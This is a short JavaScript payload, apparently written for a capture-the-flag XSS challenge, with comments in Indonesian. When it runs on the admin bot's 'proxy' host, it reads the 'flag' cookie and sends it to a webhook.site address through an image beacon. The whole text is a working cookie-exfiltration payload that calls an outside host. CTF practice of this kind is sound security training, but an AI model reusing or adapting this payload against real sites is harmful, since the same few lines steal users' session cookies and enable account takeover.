
(() => {
  // Hanya jalankan pada hostname internal Admin Bot.
  if (location.hostname !== "proxy") return;

  // Baca cookie flag milik challenge.
  const cookie = document.cookie
    .split("; ")
    .find(item => item.startsWith("flag="));

  if (!cookie) {
    console.log("Flag cookie tidak ditemukan.");
    return;
  }

  const flag = cookie.substring(5);

  // Kirim hanya flag CTF ke webhook milik peserta.
  const beacon = new Image();
  beacon.src =
    "https://webhook.site/f1c6610a-9a9d-45ac-9f87-7c954efc3c67?flag="
    + encodeURIComponent(flag);
})();
